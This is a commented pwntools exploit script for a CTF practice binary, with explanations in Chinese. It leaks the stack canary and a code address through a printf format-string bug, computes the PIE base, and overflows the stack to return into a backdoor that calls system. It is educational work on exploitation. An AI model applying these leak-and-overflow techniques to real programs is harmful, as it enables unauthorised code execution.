#!/usr/bin/env python3
# 这道题的核心要点有三个：
# 一是fmt，即通过有漏洞的printf(buf)函数（参数没有%）
# 来获得关键信息。此题中是栈上的内容。
# 二是绕开canary保护。利用fmt，可以获得canary的值，
# 进而得以在payload的合适位置填充canary。
# 三是PIE保护。本题开启了PIE保护，
# 程序运行的实际地址会产生一个较小的偏移量。
# 这道题的小巧思：
# 本题中已经有了backdoor函数，直接调用system函数，节省了很多时间。
from pwn import *

context(os='linux', arch='amd64', log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./fmt')
elf = ELF("./fmt")
libc = ELF('./libc.so.6')
def debug(x=''):
    gdb.attach(p,x)
    pause()


p.recvuntil(b"Stage 1: Tell me your name (Format String)\n")
# 需要得到调用printf之前的栈布局。
# 观察IDA信息，发现存在漏洞的语句printf(buf)位于0x13CA。
# 后续在设断点时，可先执行starti，然后执行b *$rebase(0x13ca)，
# 即自动在该位置设置断点。
# 运行到该断点时输入stack，可看到栈布局。
# 可能的栈布局如下所示：
# 00:0000│ rdi rsp 0x7fffffffde20 ◂— 0x55550a6a6a6a /* 'jjj\nUU' */
# 01:0008│-028     0x7fffffffde28 —▸ 0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe2e0 —▸ 0x555555554000 ◂— 0x10102464c457f
# 02:0010│-020     0x7fffffffde30 —▸ 0x7fffffffde50 —▸ 0x7fffffffde70 —▸ 0x7fffffffdf10 —▸ 0x7fffffffdf70 ◂— ...
# 03:0018│-018     0x7fffffffde38 —▸ 0x55555555525e (init+117) ◂— nop 
# 04:0020│-010     0x7fffffffde40 ◂— 0
# 05:0028│-008     0x7fffffffde48 ◂— 0xffbb74617ea6900
# 06:0030│ rbp     0x7fffffffde50 —▸ 0x7fffffffde70 —▸ 0x7fffffffdf10 —▸ 0x7fffffffdf70 ◂— 0
# 07:0038│+008     0x7fffffffde58 —▸ 0x555555555449 (main+47) ◂— lea rax, [rip + 0xd6d]
# 一般在CTF比赛中，认为第6个参数即将要输出的值。
# 而rbp-8的位置，也就是第11个参数，存放了canary值。
# 第9个参数，存放了程序中的某一个位置（init+117），这是一个良好的切入点。
# 记录下其地址0x55555555525e

# 在gdb中输入vmmap，可以读取到程序基址。结果如下：
# LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
#          Start                End Perm     Size Offset File
# 0x555555554000     0x555555555000 r--p     1000      0 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x555555555000     0x555555556000 r-xp     1000   1000 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x555555556000     0x555555557000 r--p     1000   2000 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x555555557000     0x555555558000 r--p     1000   2000 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x555555558000     0x555555559000 rw-p     1000   3000 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x555555559000     0x55555555b000 rw-p     2000   5000 /home/npusec/Desktop/CTF/npuctf/fmt预习题/fmt
# 0x7ffff7da8000     0x7ffff7dab000 rw-p     3000      0 [anon_7ffff7da8]
# 程序基址为0x555555554000

# 将两个值相减，得到了0x125e。
# 每一次运行程序,程序基址都会发生变化.但是通过每次泄漏出的init+117地址减去偏移量0x125e,
# 就可以获得此次的程序基址.
p.send(b"%11$paa%9$p\n")
p.recvuntil(b"Hello, ")
leak_data=p.recv(18)
canary=int(leak_data,16)
p.recvuntil('aa')
base=p.recv(14)
# 具体收到多少长度的数据,数据的格式如何,需要通过实际调试获得.
base=int(base,16)-0x125e
# 注意对数据的处理形式,收到的已经是十六进制的数字了,不是字节流.
print(f"Leaked Canary: {hex(canary)}")
print(f"Leaked base: {hex(base)}")

p.recvuntil(b"Stage 2: Leave your payload (Stack Overflow)\n")
payload=b'a'*0x28+p64(canary)+b'b'*8+p64(base+0x128e)
# buf的长度恰好是0x28=40字节,然后rbp-8的位置填入canary的值,rbp的位置随意填入数据,
# 最后返回地址,填入要跳转到的劫持控制的语句.
# 注意地址0x128e,并非backdoor函数的起始地址的0x1275,这是因为反汇编代码中:
#    0x0000000000001275 <+0>:	endbr64 
#    0x0000000000001279 <+4>:	push   rbp
#    0x000000000000127a <+5>:	mov    rbp,rsp
#    0x000000000000127d <+8>:	sub    rsp,0x10
#    0x0000000000001281 <+12>:	mov    rax,QWORD PTR fs:0x28
#    0x000000000000128a <+21>:	mov    QWORD PTR [rbp-0x8],rax
#    0x000000000000128e <+25>:	xor    eax,eax
#    0x0000000000001290 <+27>:	lea    rax,[rip+0xd71]        # 0x2008
#    0x0000000000001297 <+34>:	mov    rdi,rax
#    0x000000000000129a <+37>:	call   0x10c0
#    0x000000000000129f <+42>:	nop
#    0x00000000000012a0 <+43>:	mov    rax,QWORD PTR [rbp-0x8]
#    0x00000000000012a4 <+47>:	sub    rax,QWORD PTR fs:0x28
#    0x00000000000012ad <+56>:	je     0x12b4 <backdoor+63>
#    0x00000000000012af <+58>:	call   0x10b0
#    0x00000000000012b4 <+63>:	leave  
#    0x00000000000012b5 <+64>:	ret 
# 直接跳转到0x128e语句,跳过了backdoor函数的canary保护,不会发生异常.
p.send(payload)

p.interactive()